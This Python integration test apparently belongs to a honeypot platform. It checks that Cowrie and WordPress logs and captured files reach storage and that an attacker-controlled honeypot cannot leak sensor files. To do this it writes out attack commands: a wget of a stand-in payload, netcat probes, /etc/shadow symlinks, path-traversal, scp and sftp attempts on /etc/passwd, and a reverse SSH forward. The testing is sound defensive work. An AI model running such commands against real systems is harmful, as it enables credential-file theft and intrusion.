"""Recordings, logs and captured files on their way: sensor, controller, storage. Also after a cut of the tunnel, after the end
of a pod, and from a honeypot under the control of an attacker."""
import hashlib
import json
import shlex
import time

from common import (PYTHON, SENSORS, active, expect, holoscope, kubectl, now, on_sensors, pods, program, session, ssh, start_servers, status,
                    together, wait_for)

READY, STORE = "/var/lib/holoscope/capture/ready", "/srv/holoscope"
OLD_EVENTS = "/var/lib/holoscope/capture/events/20261201.jsonl"
ROOT_EVENTS = [f"/var/lib/holoscope/{source}/events/20261201.jsonl" for source in ("agent", "logs")]  # root writes them
SITE = {"sensor-1": "lab-1", "sensor-2": "lab-2"}
BUCKETS = {"raw/files/": "programs", "raw/": "recordings"}
SCRIPT = b"#!/bin/sh\necho lab\n"  # content of /bot.sh, see servers.py
ACCOUNT = "editor garden2024"  # of honeypots/wordpress/persona.example.json
# The connection of the check of Cowrie, which the check makes from the pod itself when the log is older than 5 minutes.
CHECK = """
import socket
with socket.create_connection(("127.0.0.1", 2222), 3) as s:
    s.settimeout(5)
    print(s.recv(4).decode())
"""
# An attacker who controls Cowrie changes the directories of its logs and captured files.
TAMPER = """
import os
base = "/cowrie/cowrie-git/var/"
os.symlink("/etc/shadow", base + "lib/cowrie/downloads/" + "a" * 64)
os.mkfifo(base + "lib/cowrie/downloads/" + "b" * 64)
open(base + "lib/cowrie/downloads/" + "c" * 64, "w").write("planted")
with open(base + "log/cowrie/cowrie.json", "ab") as f:
    f.write(b"not json \\xff\\n")
os.rename(base + "log/cowrie/cowrie.json", base + "log/cowrie/cowrie.json.old")
os.symlink("/etc/shadow", base + "log/cowrie/cowrie.json")
"""


def collect():
    """Let the controller collect, and return the sums of all sensors."""
    ssh("controller", "sudo systemctl start holoscope-collect || true", timeout=300)
    states = [json.loads(ssh("controller", f"sudo cat {STORE}/state/{s}.json")) for s in SENSORS]
    return {"files": sum(s["files"] for s in states), "bytes": sum(s["bytes"] for s in states), "problems": [p for s in states for p in s["problems"]]}


def hashes(machine, folder):
    """Return {file name: SHA-256 of the content}. The name of a compressed file has no ".zst". The folder can be a pattern."""
    each = 'for f; do case $f in *.zst) echo "$(zstd -q -d -c "$f" | sha256sum | cut -c1-64) ${f%.zst}" ;; *) sha256sum "$f" ;; esac; done'
    lines = ssh(machine, f"sudo sh -c {shlex.quote(f'find {folder} -type f -exec sh -c {shlex.quote(each)} sh {{}} +')}", timeout=120).split("\n")
    return {line.split()[1].split("/")[-1]: line.split()[0] for line in lines if line}


def stored_lines(pattern, start, sensor="sensor-1"):
    """JSON objects since this time, from the files in raw/logs that begin with this name."""
    lines = ssh("controller", f"sudo sh -c 'zstd -q -d -c {STORE}/raw/logs/site={SITE[sensor]}/sensor={sensor}/date=*/{pattern}-2*.jsonl.zst'").splitlines()
    return [e for e in map(json.loads, lines) if e.get("@timestamp", e.get("timestamp", "")) >= start]


def finish():
    """Complete the present files."""
    together(lambda: kubectl("-n holoscope rollout restart ds/logs && sudo k3s kubectl -n holoscope rollout status ds/logs --timeout=60s"),
             lambda: on_sensors(lambda s: ssh(s, "sudo systemctl restart holoscope-capture")))


def check_logs():
    """Attacks on each honeypot of sensor-1. The pod of Cowrie is deleted before the collection."""
    start = now()
    start_servers()
    holoscope("sensor-1", "release ssh")
    wait_for("outbound access", lambda: status("sensor-1")["ssh"]["outbound"] == "open")
    time.sleep(4)
    answer = session("203.0.113.70", "cd /tmp; wget http://payload.example/bot.sh; cat bot.sh")
    ssh("internet", "curl -s -o /dev/null --interface 192.0.2.78 -d 'log=admin&pwd=collected' http://203.0.113.5/wp-login.php; "
                    "echo -n 'collected probe' | nc -w 2 -s 192.0.2.79 203.0.113.98 4444")
    visit = json.loads(ssh("internet", f"python3 - 203.0.113.6 192.0.2.81 {ACCOUNT}", program("wordpress.py")))
    banner = kubectl(f"-n sensor-1 exec -i ds/ssh -- {PYTHON} -", CHECK)
    time.sleep(2)
    before = pods("ssh")
    kubectl("-n sensor-1 delete pod -l holoscope.io/experiment=ssh --wait=false")
    after = wait_for("new pod", lambda: pods("ssh").get(("sensor-1", "ssh"), before["sensor-1", "ssh"]) != before["sensor-1", "ssh"], 60)
    finish()
    result = collect()
    expect("logs and captured files are stored", result["problems"] == [] and after is not None, f"{result['files']} files, problems: {result['problems']}")

    cowrie = stored_lines("ssh-events", start)
    login = [e for e in cowrie if e.get("eventid") == "cowrie.login.success" and e["src_ip"] == "192.0.2.77"]
    download = [e for e in cowrie if e.get("eventid") == "cowrie.session.file_download" and e["src_ip"] == "192.0.2.77"]
    expect("Cowrie: the login and the download are stored after the pod was deleted", login and download and "echo lab" in answer,
           f"{len(cowrie)} events, {login[:1]}, {download[:1]}")
    output = stored_lines("ssh-output", start)
    expect("Cowrie: its last events, at the end of the pod, are stored", any("Server Shut Down" in e.get("text", "") for e in output),
           [e["text"] for e in output if "text" in e][-1:])
    web = [e for e in stored_lines("web-events", start) if e.get("source_ip") == "192.0.2.78"]
    expect("WordPress: the request is stored", [(e["target"], e.get("password")) for e in web] == [("/wp-login.php", "collected")], web[:1])
    expect("WordPress: a weak password opens the administration, and a plugin can be uploaded",
           visit["refused"] == 200 and visit["login"] == [302, "http://203.0.113.6/wp-admin/"] and visit["form"] == [200, True] and
           visit["upload"] == [200, True], visit)
    expect("WordPress: the uploaded files are neither executed nor served",
           [visit[n] for n in ("lab-tool.php", "note.txt", "absent.php")] == [[200, False], [200, False], [404, False]], visit)
    web = [e for e in stored_lines("web-events", start) if e.get("source_ip") == "192.0.2.81"]
    kept = [f for e in web if e.get("user") == "editor" for f in e.get("files", [])]
    expect("WordPress: the events have the results of the logins and the uploaded file", [e["login"] for e in web if "login" in e] ==
           ["refused", "accepted"] and [(f["field"], f["name"], f["sha256"], f["kept"]) for f in kept] ==
           [("pluginzip", "lab-tool.zip", visit["sha256"], True)], kept)
    probes = [e for e in stored_lines("scan-events", start) if e.get("data") == "collected probe"]
    expect("responder: the message is stored", len(probes) == 1, probes)
    connections = stored_lines("connections", start)
    found = {(e.get("source_ip"), e.get("source_port")): e for e in connections if e["direction"] == "in"}
    found = found.get((probes[0]["source_ip"], probes[0]["source_port"])) if probes else None
    expect("the connection of the message has its captured address and port", found and
           (found["honeypot"], found["captured_ip"], found["captured_port"]) == ("scan", "203.0.113.98", 4444), found)
    fetched = [e for e in connections if e["direction"] == "out" and e["destination_ip"] == "192.88.99.10"]
    expect("the connection of the download is stored", fetched and fetched[0]["honeypot"] == "ssh", fetched[:1])
    files = hashes("controller", f"{STORE}/raw/files")
    expect("the downloaded program is stored under its checksum", hashlib.sha256(SCRIPT).hexdigest() in files and
           all(name == value for name, value in files.items()), sorted(files))
    captured = [json.loads(line) for line in ssh("sensor-1", "sudo sh -c 'cat /var/lib/holoscope/logs/events/*.jsonl'").splitlines()]
    kinds = {e["source"] for e in captured if e["event"] == "captured-file" and e["sha256"] in files}
    expect("the uploaded plugin is stored under its checksum", visit["sha256"] in files, visit["sha256"])
    expect("events name the source of the captured files", {"downloads", "tty", "uploads"} <= kinds, kinds)
    counted = {e["source"]: e["lines"] for e in captured if e["event"] == "check-lines" and e["honeypot"] == "ssh" and e["@timestamp"] >= start}
    named = [e for e in cowrie if e.get("src_ip") == "127.0.0.1"] + [e for e in output if ",127.0.0.1] " in e.get("text", "")]
    named += [e for e in connections if "127.0.0.1" in (e.get("source_ip"), e.get("destination_ip"))]
    expect("Cowrie: the lines of a check connection are counted, and nothing of the connection is stored",
           banner.strip() == "SSH-" and counted.get("events", 0) >= 2 and counted.get("output", 0) >= 3 and not named,
           f"{banner.strip()}, {counted}, {named[:2]}")


def check_tampering():
    """The sensor reads nothing outside the volumes of a honeypot that an attacker controls."""
    start = now()
    out = kubectl(f"-n sensor-1 exec -i ds/ssh -- {PYTHON} -", TAMPER)
    time.sleep(3)
    finish()
    result = collect()
    text = ssh("controller", f"sudo sh -c 'zstd -q -d -c {STORE}/raw/logs/site=lab-1/sensor=sensor-1/date=*/ssh-events-2*.jsonl.zst'")
    files = hashes("controller", f"{STORE}/raw/files")
    leaked = ssh("controller", f"sudo find {STORE}/raw/logs {STORE}/raw/files -name '*.zst' -exec zstd -q -d -c {{}} + | grep -a -m 1 -E 'root:[*!$]'; echo end")
    errors = [json.loads(line) for line in ssh("sensor-1", "sudo sh -c 'cat /var/lib/holoscope/logs/events/*.jsonl'").splitlines()]
    errors = [e for e in errors if e["event"] == "source-refused" and e["@timestamp"] >= start]
    expect("a changed log and planted files are data", out == "" and result["problems"] == [] and "data_base64" in text and
           hashlib.sha256(b"planted").hexdigest() in files, f"{out[-200:]} {result['problems']} {len(files)} files")
    expect("links to files of the sensor are refused and reported", leaked == "end" and bool(errors), errors[:1])
    kubectl("-n sensor-1 delete pod -l holoscope.io/experiment=ssh --wait=false")


def check_cut():
    """The tunnel is cut when 20 MB of a file have arrived."""
    name, size = "traffic-20261202T000000Z.pcapng", 400 << 20
    ssh("sensor-1", f"sudo -u holoscope-capture sh -c 'head -c {size} /dev/urandom > {READY}/{name}'", timeout=60)
    large = hashes("sensor-1", READY)[name]
    part = f"{STORE}/raw/packets/site=lab-1/sensor=sensor-1/date=2026-12-02/{name}.partial"
    cut = f"until [ $(stat -c %s {part} 2>/dev/null || echo 0) -gt 20000000 ]; do sleep 0.02; done; ip link set control0 down"
    ssh("controller", f"sudo systemd-run -q --collect --property=RuntimeMaxSec=120 bash -c {shlex.quote(cut)}")
    first = collect()
    partial = int(ssh("controller", f"sudo stat -c %s {part} || echo 0"))
    expect("a cut of the tunnel is reported, and the sensor keeps the file", first["problems"] and 0 < partial < size and
           name in hashes("sensor-1", READY), f"{partial >> 20} of {size >> 20} MiB, {first['problems'][:1]}")
    ssh("controller", "sudo systemctl restart wg-quick@control0")
    wait_for("tunnel", lambda: ssh("controller", "nc -z -w 2 10.99.0.2 22 && nc -z -w 2 10.99.0.3 22 && echo yes").endswith("yes"), 90)
    second = collect()
    expect("the next round continues and completes the file", second["problems"] == [] and hashes("controller", f"{STORE}/raw").get(name) == large and
           second["bytes"] < size and name not in hashes("sensor-1", READY), f"{second['bytes'] >> 20} MiB, {second['problems'][:1]}")


def check_key():
    """What the key of the controller allows at a sensor."""
    options = "-i /etc/holoscope/collect.key -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=5"
    target = f"{options} holoscope-capture@10.99.0.2"
    user = "sudo -u holoscope-collect"
    attempts = {"nothing": f"ssh {target} list", "another command": f"ssh {target} id", "a shell": f"echo id | ssh {target}",
                "a terminal": f"ssh -tt -o LogLevel=INFO {target} list 2>&1 </dev/null | grep -c 'PTY allocation request failed'",
                "a file outside": f"ssh {target} get packets/../../../../etc/passwd 0",
                "copying files": f"scp {options} holoscope-capture@10.99.0.2:/etc/passwd /tmp/stolen",
                "SFTP": f"echo 'get /etc/passwd /tmp/stolen' | sftp -b - {target}"}
    answers = together(*(lambda c=c: ssh("controller", f"({user} sh -c {json.dumps(c)}; ls /tmp/stolen) 2>/dev/null; echo end", timeout=40) for c in attempts.values()))
    for what, r in zip(attempts, answers):
        if what == "nothing":
            expect("control: an allowed request has an answer", "events-capture/20261201.jsonl" in r, repr(r[:80]))
        else:
            refused = "1\nend" if what == "a terminal" else "end"  # SSH reports the terminal that the sensor refuses
            expect(f"the key does not allow {what}", r == refused, repr(r[:80]))
    command = f"ssh -N -o ExitOnForwardFailure=yes -R 7000:127.0.0.1:22 {target}; echo ended"
    forward = ssh("controller", f"{user} timeout 6 sh -c {json.dumps(command)} 2>&1", timeout=40)
    expect("the key does not allow port forwarding", "ended" in forward, repr(forward[-80:]))


def check_upload():
    """All collected files arrive in their bucket. The controller deletes them after the time limit, and only then."""
    ssh("controller", "sudo systemctl start holoscope-upload || true", timeout=180)
    result = json.loads(ssh("controller", "sudo cat /var/lib/holoscope-upload/upload.json"))
    listing = "sudo sh -c 'cd {} && find {} -type f -not -name \"*.partial\" -exec sha256sum {{}} +'"
    local = {line.split()[1]: line.split()[0] for line in ssh("controller", listing.format(STORE, "raw")).splitlines()}
    stored = {line.split()[1]: line.split()[0] for line in ssh("internet", listing.format("/srv/objects", ". ")).splitlines()}
    wanted = {f"./{next(b for start, b in BUCKETS.items() if name.startswith(start))}/{name}": value for name, value in local.items()}
    expect("the storage has each file in its bucket", result["problems"] == [] and local and wanted.items() <= stored.items(),
           f"{len(local)} files, {result['problems']}")
    ssh("controller", "sudo sed -i.test 's/\"keep_days\": 7/\"keep_days\": 0/' /etc/holoscope/upload.json; sleep 1; sudo systemctl start holoscope-upload; "
                      "sudo mv /etc/holoscope/upload.json.test /etc/holoscope/upload.json", timeout=60)
    expect("the controller deletes delivered files", ssh("controller", f"sudo find {STORE}/raw -type f") == "")


def run():
    ssh("controller", "sudo systemctl stop holoscope-collect.timer holoscope-upload.timer holoscope-collect holoscope-upload", timeout=120)
    active()
    event = json.dumps({"@timestamp": "2026-12-01T00:00:00Z", "event": "test"}) + "\n"
    ssh("sensor-1", f"sudo -u holoscope-capture tee {OLD_EVENTS}", event)
    for path in ROOT_EVENTS:
        ssh("sensor-1", f"sudo tee {path}", event)
    finish()
    before, start = on_sensors(lambda s: hashes(s, READY)), now()
    result = collect()
    plain = ssh("controller", f"sudo find {STORE}/raw -type f -newermt {start} ! -name '*.zst'")
    expect("the controller compresses each file that it stores", result["files"] > 0 and plain == "", f"{result['files']} files, plain: {plain[:200]!r}")
    stored = {s: hashes("controller", f"{STORE}/raw/*/site={SITE[s]}/sensor={s}") for s in SENSORS}  # both can have the same name
    missing = {s: b.items() - stored[s].items() for s, b in before.items()}
    expect("all recordings are stored with the same content", result["problems"] == [] and all(before.values()) and not any(missing.values()),
           f"{result['files']} files, {result['bytes']} bytes, problems: {result['problems']}, missing: {missing}")
    left = on_sensors(lambda s: hashes(s, READY).keys() & before[s].keys())
    expect("the sensors have deleted them", not any(left.values()), left)
    expect("events of finished days are stored, and the sensor has deleted them",
           all(f"{source}-20261201.jsonl" in stored["sensor-1"] for source in ("capture", "agent", "logs")) and
           ssh("sensor-1", f"sudo ls {OLD_EVENTS} {' '.join(ROOT_EVENTS)} 2>/dev/null | wc -l") == "0",
           sorted(n for n in stored["sensor-1"] if n.endswith("jsonl") and "events" not in n)[:5])
    check_logs()
    check_tampering()
    check_cut()
    ssh("sensor-1", f"sudo -u holoscope-capture tee {OLD_EVENTS}", event)  # a finished file for the list in check_key
    check_key()
    check_upload()
    ssh("sensor-1", f"sudo rm -f {OLD_EVENTS}")
    ssh("controller", "sudo systemctl start holoscope-collect.timer holoscope-upload.timer")
